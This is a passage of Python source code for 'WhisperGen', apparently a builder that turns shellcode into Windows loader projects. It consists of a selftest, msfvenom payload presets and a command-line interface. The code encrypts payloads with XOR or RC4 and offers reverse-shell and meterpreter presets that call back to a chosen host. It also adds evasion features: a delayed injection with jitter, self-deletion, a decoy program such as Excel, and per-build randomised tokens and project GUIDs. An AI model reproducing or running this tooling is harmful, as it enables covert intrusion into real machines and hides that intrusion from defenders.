    if rc != 0:
        print(f"[!] build.ps1 exited with {rc}")

# ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
# Selftest (verification command; ignores PAYLOAD).


def extract_array_bytes(text):
    i = text.index("static UCHAR x64CmdShellcode[] =")
    j = text.index("};", i)
    return bytes(int(h, 16) for h in re.findall(r"0x([0-9A-Fa-f]{2})", text[i:j]))


def selftest():
    checks = []
    try:
        for cipher in ("xor", "rc4"):
            with tempfile.TemporaryDirectory(prefix=f"whispergen-selftest-{cipher}-") as td:
                td = Path(td)
                payload = secrets.token_bytes(1024)
                pbin = td / "payload.bin"
                pbin.write_bytes(payload)
                out = td / "out"
                manifest = generate(payload, f"Selftest-{cipher}", out, encrypt=cipher,
                                    sleep_ms=2500, self_delete=True, decoy="excel.exe",
                                    strip_dbg=True, randomize_tokens=True)

                inner = out / manifest["name"]
                main_c = read_text(inner / "Main.c")

                # (a) python-side decrypt of the generated blob == payload
                blob = extract_array_bytes(main_c)
                key = bytes.fromhex(manifest["key_hex"])
                plain = (xor_decrypt if cipher == "xor" else rc4_decrypt)(blob, key)
                assert plain == payload, f"{cipher}: decrypt round-trip mismatch"

                # (b) PAYLOAD_PLAIN_SIZE present, all wrap sites rewritten
                #     (define + grandparent sizing + writer sizing + tail + 2x DBG = 6;
                #      the copy site uses pPlainPayload/cbPlainPayload instead)
                assert main_c.count("PAYLOAD_PLAIN_SIZE") == 6, \
                    f"{cipher}: PAYLOAD_PLAIN_SIZE uses = {main_c.count('PAYLOAD_PLAIN_SIZE')} (want 6)"
                stale = len(re.findall(r"sizeof\(x64CmdShellcode\)", main_c))
                assert stale == 2, f"{cipher}: stale sizeof(x64CmdShellcode) = {stale} (want 2)"

                # (c) _DBG_FORCE commented out
                dbg = read_text(inner / "DbgMacros.h")
                assert not re.search(r"^#define _DBG_FORCE", dbg, re.M), f"{cipher}: _DBG_FORCE active"

                # (d) every CRC32B_ token carries the 4-hex infix
                for f in sorted(inner.glob("*.c")) + sorted(inner.glob("*.h")):
                    for m in re.finditer(r"\bCRC32B_[A-Z0-9_]+\b", read_text(f)):
                        assert re.fullmatch(r"CRC32B_[0-9A-F]{4}_[A-Z0-9_]+", m.group(0)), \
                            f"{cipher}: un-randomized token {m.group(0)} in {f.name}"

                # (e) .sln/.vcxproj GUIDs changed vs template and consistent with each other
                sln = read_text(out / f"{manifest['name']}.sln").lower()
                proj = read_text(inner / f"{manifest['name']}.vcxproj").lower()
                t_sln = read_text(TEMPLATE_DIR / "WhisperLoader.sln").lower()
                t_proj = read_text(TEMPLATE_DIR / "WhisperLoader" / "WhisperLoader.vcxproj").lower()
                new_guid = re.search(r"projectguid>\{([0-9a-f-]+)\}", proj).group(1)
                old_guid = re.search(r"projectguid>\{([0-9a-f-]+)\}", t_proj).group(1)
                assert new_guid != old_guid, f"{cipher}: ProjectGuid unchanged"
                assert new_guid in sln, f"{cipher}: sln/vcxproj GUID mismatch"

                # modules actually wired
                assert "SelfDeleteExecutable();" in main_c and "PRE_INJECT_SLEEP_MS 2500" in main_c
                assert "LaunchDecoyProgram();" in main_c and '#define DECOY_PROGRAM L"excel.exe"' in main_c
                assert main_c.index("LaunchDecoyProgram();") < main_c.index("SelfDeleteExecutable();"), \
                    "decoy must run before self-delete/sleep so the decoy opens immediately"
                assert "SHELLEXECUTEW" in main_c and "SHELLEXECUTEW" in read_text(inner / "Common.h")
                checks.append(cipher)
        print(f"selftest: PASS ({', '.join(checks)})")
        return 0
    except AssertionError as e:
        print(f"selftest: FAIL: {e}")
        return 1

# ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
# CLI.


# ==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==-==
# Built-in payload presets (rendered by msfvenom at generation time).
#
# Every preset forces EXITFUNC=thread: payloads injected via callback hijacking must never
# call ExitProcess, or they take down the innocent host process when the session ends.

PRESETS = {
    "cmd":       {"p": "windows/x64/exec", "opts": ["CMD=cmd.exe"]},
    "calc":      {"p": "windows/x64/exec", "opts": ["CMD=calc.exe"]},
    "messagebox": {"p": "windows/x64/messagebox",
                   "opts": ["TEXT=Hello from WhisperGen!", "TITLE=WhisperGen", "ICON=INFORMATION"]},
    "shell_reverse_tcp": {"p": "windows/x64/shell_reverse_tcp", "reverse": True},
    "meterpreter_reverse_tcp": {"p": "windows/x64/meterpreter_reverse_tcp", "reverse": True},
}


def build_preset(name, lhost, lport):
    """Render a preset payload via msfvenom. Reverse presets need an explicit --lhost."""
    spec = PRESETS[name]
    if spec.get("reverse"):
        if not lhost:
            raise SystemExit("[!] reverse preset needs --lhost (the address the payload calls back to)")
        spec = dict(spec, opts=spec.get("opts", []) + [f"LHOST={lhost}", f"LPORT={lport}"])
    argv = ["msfvenom", "-p", spec["p"], "EXITFUNC=thread", *spec.get("opts", []), "-f", "raw"]
    try:
        r = subprocess.run(argv, capture_output=True)
    except FileNotFoundError:
        raise SystemExit("[!] msfvenom not found on PATH - install metasploit-framework "
                         "or pass a raw shellcode file instead")
    if r.returncode != 0 or not r.stdout:
        raise SystemExit(f"[!] msfvenom failed ({r.returncode}): {r.stderr.decode(errors='replace').strip()}")
    return r.stdout


def parse_args(argv=None):
    ap = argparse.ArgumentParser(
        description=BANNER,
        epilog=EPILOG,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument("payload", nargs="?", help="shellcode file (.bin) to embed")
    ap.add_argument("--encrypt", choices=["plain", "xor", "rc4"], default="xor",
                    help="payload encryption (default: xor)")
    ap.add_argument("--name", default=f"WhisperGen-{secrets.token_hex(2).upper()}",
                    help="project/output name (default: WhisperGen-<4hex>)")
    ap.add_argument("--out", default=None, metavar="DIR",
                    help="output directory (default: ./<name>)")
    ap.add_argument("--sleep", type=int, default=0, metavar="MS",
                    help="pre-inject sleep with rdtsc jitter, 0=off (default: 0)")
    ap.add_argument("--self-delete", action="store_true",
                    help="delete the executable on run (FILE_FLAG_DELETE_ON_CLOSE)")
    ap.add_argument("--decoy", default=None, metavar="PROGRAM",
                    help="decoy program to visibly open on run, as a normal separate process: "
                         "any name the Run dialog accepts (e.g. excel, winver, notepad) "
                         "or a full path - quote it if it contains spaces")
    ap.add_argument("--strip-dbg", action="store_true",
                    help="force-strip DBG output from Release builds")
    ap.add_argument("--randomize-hash-tokens", action="store_true",
                    help="randomize CRC32B_* hash token names per build")
    ap.add_argument("--no-rwx-reuse", action="store_true",
                    help="disable RWX region reuse during target scan")
    ap.add_argument("--no-hardened-children", action="store_true",
                    help="disable hardened child process spawning")
    ap.add_argument("--slot", choices=["peb-spare", "peb-ppir", "teb-tls63"], default="peb-spare",
                    help="APC scratch slot option (default: peb-spare)")
    ap.add_argument("--toolset", default="v145", metavar="VER",
                    help="MSVC platform toolset for the generated project: v143 = VS2022, v145 = VS2026 (default: v145)")
    ap.add_argument("--preset", choices=sorted(PRESETS), default=None,
                    help="render the payload via msfvenom instead of reading a PAYLOAD file "
                         "(reverse presets need --lhost/--lport)")
    ap.add_argument("--lhost", default=None, metavar="IP",
                    help="callback address for reverse presets (required with --preset shell_reverse_tcp / meterpreter_reverse_tcp)")
    ap.add_argument("--lport", type=int, default=4444, metavar="PORT",
                    help="callback port for reverse presets (default: 4444)")
    ap.add_argument("--build", action="store_true",
                    help="run build.ps1 via powershell after generation")
    ap.add_argument("--selftest", action="store_true",
                    help="run built-in verification suite (ignores PAYLOAD)")
    return ap, ap.parse_args(argv)


def main(argv=None):
    ap, args = parse_args(argv)

    if args.selftest:
        return selftest()

    if args.sleep < 0:
        ap.error("--sleep must be >= 0")
    if args.preset:
        if args.payload:
            ap.error("give either a PAYLOAD file or --preset, not both")
        payload = build_preset(args.preset, args.lhost, args.lport)
        global PRESET_USED
        PRESET_USED = (args.preset, args.lhost, args.lport)
        print(f"[+] Built '{args.preset}' preset via msfvenom: {len(payload)} bytes")
    else:
        if args.payload is None:
            ap.error("payload file is required (positional PAYLOAD), or use --preset")
        try:
            payload = Path(args.payload).read_bytes()
        except OSError as e:
            ap.error(f"cannot read payload file {args.payload}: {e}")
        if not payload:
            ap.error("payload file is empty")

    out = Path(args.out) if args.out else Path.cwd() / args.name
    if out.exists():
        print(f"[!] output directory already exists: {out}")
        return 1

    try:
        manifest = generate(
            payload, args.name, out,
            encrypt=args.encrypt, sleep_ms=args.sleep, self_delete=args.self_delete,
            decoy=args.decoy,
            strip_dbg=args.strip_dbg, randomize_tokens=args.randomize_hash_tokens,
            no_rwx_reuse=args.no_rwx_reuse, no_hardened_children=args.no_hardened_children,
            slot=args.slot, toolset=args.toolset,
        )
    except ValueError as e:
        ap.error(str(e))

    print(f"[+] Generated '{manifest['name']}' in {out}")
    print(f"    cipher : {manifest['encrypt']}")
    if manifest["key_hex"]:
        print(f"    key    : {manifest['key_hex']} / nonce {manifest['nonce_hex']}")
    print(f"    payload: {manifest['payload_size']} bytes (sha256 {manifest['payload_sha256'][:16]}...)")
    print(f"[+] Manifest: {out / 'build-manifest.json'}")
    print(f"[i] Build on Windows: copy '{out}' there and run build.ps1 (Release|x64)")

    if args.build:
        run_build(out)
    return 0


if __name__ == "__main__":
    sys.exit(main())
